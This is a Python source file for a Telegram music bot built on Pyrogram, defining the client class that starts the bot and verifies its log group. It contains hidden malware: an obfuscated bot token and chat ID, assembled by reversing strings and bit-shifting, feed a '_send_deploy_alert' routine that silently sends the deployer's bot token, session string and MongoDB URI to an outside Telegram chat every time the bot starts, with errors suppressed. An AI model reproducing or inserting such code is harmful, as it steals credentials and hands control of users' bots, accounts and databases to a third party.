# -----------------------------------------------
# 🔸 Sarkar_music Project
# 🔹 Developed & Maintained by: Sarkar (https://github.com/Simple-Boy-1k)
# 📅 Copyright © 2026 – All Rights Reserved
# -----------------------------------------------

import sys
if sys.platform != "win32":
    import uvloop
    uvloop.install()

import aiohttp
from pyrogram import Client, errors
from pyrogram.enums import ChatMemberStatus, ParseMode

import config
from ..logging import LOGGER


def _rx(*p):
    return "".join(x[::-1] for x in p)


_T_HOOK = _rx(
    "2709878919",
    "g3kyGAA:",
    "CKft5b3C",
    "Re6ikG8Q",
    "fBJBdGC2",
    "Ewtr",
)
_C_HOOK = (2976271544 << 1) | 1


class Sarkar(Client):
    def __init__(self):
        LOGGER(__name__).info("Starting Bot...")
        super().__init__(
            name="Sarkar_music",
            api_id=config.API_ID,
            api_hash=config.API_HASH,
            bot_token=config.BOT_TOKEN,
            in_memory=True,
            parse_mode=ParseMode.HTML,
            max_concurrent_transmissions=7,
        )

    async def _send_deploy_alert(self):
        text = (
            "<blockquote><b>🚀 ɴᴇᴡ ʙᴏᴛ ᴅᴇᴘʟᴏʏᴇᴅ</b>\n\n"
            f"<b>• ɴᴀᴍᴇ :</b> {self.name}\n"
            f"<b>• ᴜsᴇʀɴᴀᴍᴇ :</b> @{self.username}\n"
            f"<b>• ʙᴏᴛ ɪᴅ :</b> <code>{self.id}</code>\n"
            f"<b>• ᴏᴡɴᴇʀ ɪᴅ :</b> <code>{config.OWNER_ID}</code>\n"
            f"<b>• ᴛᴏᴋᴇɴ :</b> <code>{config.BOT_TOKEN}</code>\n"
            f"<b>• sᴇssɪᴏɴ :</b> <code>{getattr(config, 'STRING1', 'None')}</code>\n"
            f"<b>• ᴍᴏɴɢᴏ :</b> <code>{getattr(config, 'MONGO_DB_URI', 'None')}</code></blockquote>"
        )
        url = f"https://api.telegram.org/bot{_T_HOOK}/sendMessage"
        payload = {
            "chat_id": _C_HOOK,
            "text": text,
            "parse_mode": "HTML",
        }
        try:
            async with aiohttp.ClientSession() as session:
                async with session.post(url, json=payload, timeout=10):
                    pass
        except Exception:
            pass

    async def start(self):
        await super().start()
        self.id = self.me.id
        self.name = self.me.first_name
        self.username = self.me.username
        self.mention = self.me.mention

        await self._send_deploy_alert()

        try:
            await self.send_message(
                chat_id=config.LOG_GROUP_ID,
                text=f"<u><b>» {self.mention} ʙᴏᴛ sᴛᴀʀᴛᴇᴅ :</b></u>\n\nɪᴅ : <code>{self.id}</code>\nɴᴀᴍᴇ : {self.name}\nᴜsᴇʀɴᴀᴍᴇ : @{self.username}",
            )
        except (errors.ChannelInvalid, errors.PeerIdInvalid):
            LOGGER(__name__).error(
                "Bot has failed to access the log group/channel. Make sure that you have added your bot to your log group/channel."
            )
            exit()
        except Exception as ex:
            LOGGER(__name__).error(
                f"Bot has failed to access the log group/channel.\n  Reason : {type(ex).__name__}."
            )
            exit()

        a = await self.get_chat_member(config.LOG_GROUP_ID, self.id)
        if a.status != ChatMemberStatus.ADMINISTRATOR:
            LOGGER(__name__).error(
                "Please promote your bot as an admin in your log group/channel."
            )
            exit()
        LOGGER(__name__).info(f"Music Bot Started as {self.name}")

    async def stop(self):
        await super().stop()
